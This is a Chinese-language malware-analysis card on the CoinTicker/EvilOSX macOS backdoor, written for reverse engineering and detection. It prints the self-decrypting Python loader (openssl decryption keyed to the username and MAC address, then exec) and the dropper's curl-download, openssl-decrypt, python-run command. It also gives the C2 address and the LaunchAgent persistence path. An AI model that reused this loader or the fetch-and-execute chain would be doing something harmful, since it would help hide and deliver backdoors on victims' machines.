---
id: code-analysis-reverse-obfuscation-python-openssl-exec-user-mac-derived-key
title: Python 自解密执行：exec(os.popen("echo <base64> | openssl aes-256-cbc -A -d -a -k %s -md md5" % get_uid()))，口令为 用户名-uuid.getnode()（MAC）逐字符 hex 拼接
type: scenario
domain: code-analysis
path: code-analysis/reverse/obfuscation
technique: python-openssl-exec-user-mac-derived-key
tags:
- python
- obfuscation
- openssl
- aes-256-cbc
- self-decrypt
- exec
- macos
- evil-osx
- malware
- host-binding
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1407
  verified_at: '2026-12-20T05:21:02+08:00'
  notes: 已对照原文核对：get_uid() = ''.join(x.encode('hex') for x in (getpass.getuser()+'-'+str(uuid.getnode())))、exec(''.join(os.popen("echo 'U2Fsd...' | openssl aes-256-cbc -A -d -a -k %s -md md5" % get_uid()).readlines())) 与原文代码一致；外层 curl 下载 info.enc→openssl -k 111111qq 解密 .info.py→python 与原文命令逐字一致；解密明文为 EvilOSX bot.py（Marten4n6/4.1.1，改连 185.206.144.226:1339）与原文一致；原文密文截断、无法直接复现明文，卡内已注明未实测；已把原文仅写『软件会创建』之处改为不细分为 .info.py 创建；Python3 等价命令为示意，未实测。
url: /docs/code-analysis/reverse/obfuscation/code-analysis-reverse-obfuscation-python-openssl-exec-user-mac-derived-key/
draft: false
kb_aliases:
- Python openssl 自解密 exec
- getpass.getuser uuid.getnode 密钥
- 用户名 MAC 派生口令
- openssl aes-256-cbc -A -d -a -k
- os.popen exec 解密执行
- EvilOSX bot.py 解密
- 主机绑定口令自解密
---

## 一句话结论

恶意 Python 脚本把真实代码用 OpenSSL AES-256-CBC 加密成 base64 字符串，运行时用 `os.popen` 调 openssl 解密后 `exec`；本例的口令不是硬编码常量，而是把"用户名-uuid.getnode()"逐字符 hex 编码拼成的字符串（绑定当前用户与 MAC 地址），使密文只能在受害机该用户下解开——分析时按同一公式重算口令即可解出明文（本例为 EvilOSX 后门的 `bot.py`，版本 4.1.1）。

## 原理

- **原文代码结构**（在 `~/Library/Containers/` 下的随机名脚本，原文记录为 `.UpQZdhkKfCdSYxg` / `plQqVfeJvGo`）：

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
import os
import getpass
import uuid

def get_uid():
    return "".join(x.encode("hex") for x in (getpass.getuser() + "-" + str(uuid.getnode())))

exec("".join(os.popen("echo 'U2FsdGVkX19...（base64 密文）...' | openssl aes-256-cbc -A -d -a -k %s -md md5" % get_uid()).readlines()))
```

- **为什么成立**：`getpass.getuser()` 取当前用户名；`uuid.getnode()` 返回网卡 MAC 的 48 位整数；两者在本机与当前用户下稳定且可复现。`get_uid()` 把 `用户名-uuid.getnode()` 的每个字符转成两位十六进制（Python2 `x.encode("hex")`）后作为 openssl 的口令（`-k`），`-md md5` 指定口令派生摘要，`-a -A` 为单行 base64 模式，`aes-256-cbc` 为对称算法，`-d` 解密；`os.popen` 拿到的明文经 `exec` 直接作为 Python 代码执行。
- **效果**：脚本自身只有解密逻辑，看不到 C2、命令等任何行为字符串；密文与主机/用户绑定（换机或换用户名口令即不对），提高静态分析与样本搬运难度。
- **两层解密链（原文）**：外层是 CoinTicker 恶意 App 启动时执行的 shell 命令——`nohup curl -k -L -o /tmp/.info.enc https://github.com/youarenick/newProject/raw/master/info.enc; openssl enc -aes-256-cbc -d -in /tmp/.info.enc -out /tmp/.info.py -k 111111qq; python /tmp/.info.py`（从 GitHub 下载加密文件、静态口令 `111111qq` 解密成隐藏 `.py` 并执行）；`.info.py` 落地后，软件在 `~/Library/Containers/` 隐藏目录写入上述 Python 自解密脚本（原文只写『软件会』，未细分由 App 还是 `.info.py` 创建），解密出的明文即 EvilOSX 的 `bot.py`（`__author__ = "Marten4n6"`、`__version__ = "4.1.1"`，被修改为与 `185.206.144.226:1339` 通信）。
- **为什么可解**：口令虽然绑定主机，但公式在脚本里明文可见；在受害机同一用户上下文运行同样的 openssl 命令、或在分析机用样本记录的用户名与 MAC 重算 `get_uid()`，都能解出明文。

## 触发条件

- 样本是 Python 脚本（或投递脚本），其中存在 `os.popen`/`os.system`/`subprocess` 调 `openssl ... -d ... -k <变量>` 并配合 `exec`/`eval` 的动态执行结构。
- 口令由 `getpass.getuser()`、`uuid.getnode()` 等主机/用户属性派生（或硬编码静态口令）。
- 复现解密需要受害机的用户名与 MAC（可从系统信息/EDR 遥测获得），或直接在受害机上执行。

## 利用步骤

（分析者解密还原步骤）

1. 读脚本，定位 `get_uid()` 公式与 openssl 命令行参数（`aes-256-cbc -A -d -a -k -md md5`）。
2. 取受害机用户名与 `uuid.getnode()` 值，按同一公式计算口令；或在受害机以同一用户直接运行原脚本（观察 exec 前的结果）。
3. 把 base64 密文 echo 给 openssl 解密，得到明文 Python。
4. 阅读明文（本例为 EvilOSX `bot.py`，含 C2 配置与模块加载逻辑），提取 IOC。

## PoC

原文解密逻辑（Python2）：

```python
def get_uid():
    return "".join(x.encode("hex") for x in (getpass.getuser() + "-" + str(uuid.getnode())))

exec("".join(os.popen("echo 'U2FsdGVkX19GsbCj4lq2hzo27vqseHTtKbNTx9...（base64 密文，原文截断）' | openssl aes-256-cbc -A -d -a -k %s -md md5" % get_uid()).readlines()))
```

等价的离线计算与解密（Python3 写法，非原文，未实测）：

```bash
# 1) 计算口令（用户名 + '-' + uuid.getnode() 的十进制字符串，逐字符 hex）
KEY=$(python3 -c 'import getpass,uuid; print("".join("%02x"%ord(c) for c in getpass.getuser()+"-"+str(uuid.getnode())))')

# 2) 单行 base64 密文 -> openssl 解密
echo '<base64 blob>' | openssl aes-256-cbc -A -d -a -k "$KEY" -md md5
```

说明：原文密文以 `...` 截断，无法直接复现明文；解密后据原文为 EvilOSX `bot.py`，头部可见 `__version__ = "4.1.1"`。

## 变体与关联

- 外层 dropper 的静态口令 openssl 解密写法（`curl -k -L -o /tmp/.info.enc ...; openssl enc -aes-256-cbc -d -in ... -out /tmp/.info.py -k 111111qq; python /tmp/.info.py`）见 [[defense-detection-cointicker-evilosx-eggshell-macos-backdoor-ioc]]。
- 其它 Python 脚本混淆/还原：[[code-analysis-reverse-obfuscation-python-chr-round-complex-string-dynamic-deobfuscation]]、[[code-analysis-reverse-obfuscation-python-ast-control-flow-flattening]]、[[code-analysis-reverse-obfuscation-python-ast-identifier-attribute-rename]]。
- macOS 侧持久化：本题样本写 `~/Library/LaunchAgents/.espl.plist` 周期重跑下载命令，见 [[defense-detection-cointicker-evilosx-eggshell-macos-backdoor-ioc]]；同类 LaunchAgent 持久化机制见 [[pentest-persistence-macos-pkg-postinstall-launchagent-quarantine-loader]]。
- 变体：口令也可以是固定字符串（`-k 111111qq`）、或主机信息（用户名/MAC/序列号）的任意拼接再做 hex/哈希；识别要点是"openssl -d -k <动态口令> + exec"结构。

## 检测与防御

- 检测：进程命令行出现 `openssl aes-256-cbc -A -d -a -k ... -md md5`（尤其是 `python` 子进程发起的 `os.popen`）；python 脚本含 `os.popen(...openssl...)` 与 `exec(`/`eval(` 相邻结构；macOS 上疑似后门在 `~/Library/Containers/`、`/tmp` 写隐藏文件。
- 防御：应用白名单/公证（阻止未知 App 运行任意 shell/python）、EDR 对脚本解释器拉起 openssl 解密并立即执行的行为告警；出站限制 GitHub raw 等公共托管下载后的脚本执行。
- 边界：host-bound 口令只增加静态分析门槛，不构成真正秘密——受害者机信息可得，分析可在 exec 前动态 dump 明文。
